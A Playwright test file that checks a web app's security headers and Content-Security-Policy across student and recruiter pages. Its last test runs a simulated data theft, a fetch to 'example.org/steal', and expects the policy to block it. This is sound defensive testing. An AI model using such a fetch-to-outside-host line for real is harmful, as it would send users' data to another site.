import { expect, test, type Page } from "@playwright/test";
import { register, unique } from "./helpers";

/** Collects anything the browser reports as a Content-Security-Policy violation or a page crash. */
function watch(page: Page) {
  const problems: string[] = [];
  page.on("console", (msg) => {
    if (/content security policy|refused to (load|execute|connect|apply)/i.test(msg.text())) problems.push(msg.text());
  });
  page.on("pageerror", (err) => problems.push(`page error: ${err.message}`));
  return problems;
}

test.describe("security headers", () => {
  test("every page sends the headers, and the policy blocks framing", async ({ page }) => {
    const response = await page.goto("/");
    const h = response!.headers();
    expect(h["content-security-policy"]).toContain("frame-ancestors 'none'");
    expect(h["content-security-policy"]).toContain("object-src 'none'");
    expect(h["x-content-type-options"]).toBe("nosniff");
    expect(h["x-frame-options"]).toBe("DENY");
    expect(h["referrer-policy"]).toBeTruthy();
    expect(h["x-powered-by"]).toBeUndefined();
  });

  test("no page breaks under the policy (no CSP violations, no crashes)", async ({ browser }) => {
    const student = await browser.newContext();
    const sp = await student.newPage();
    const studentProblems = watch(sp);
    await register(sp, "student", unique("Csp Student"), `${unique("csp-s")}@example.com`);
    for (const path of ["/", "/auth", "/internships", "/resume"]) {
      await sp.goto(path);
      await sp.waitForLoadState("networkidle");
    }
    expect(studentProblems).toEqual([]);

    const company = await browser.newContext();
    const cp = await company.newPage();
    const companyProblems = watch(cp);
    await register(cp, "company", unique("Csp Company"), `${unique("csp-c")}@example.com`);
    await cp.goto("/recruiter");
    await cp.waitForLoadState("networkidle");
    expect(companyProblems).toEqual([]);

    await student.close();
    await company.close();
  });

  test("a script cannot send data to another website", async ({ page }) => {
    // A script that tried to send data to another origin must be refused by connect-src.
    await page.goto("/");
    const result = await page.evaluate(async () => {
      try {
        await fetch("https://example.org/steal", { mode: "no-cors" });
        return "sent";
      } catch {
        return "blocked";
      }
    });
    expect(result).toBe("blocked");
  });
});
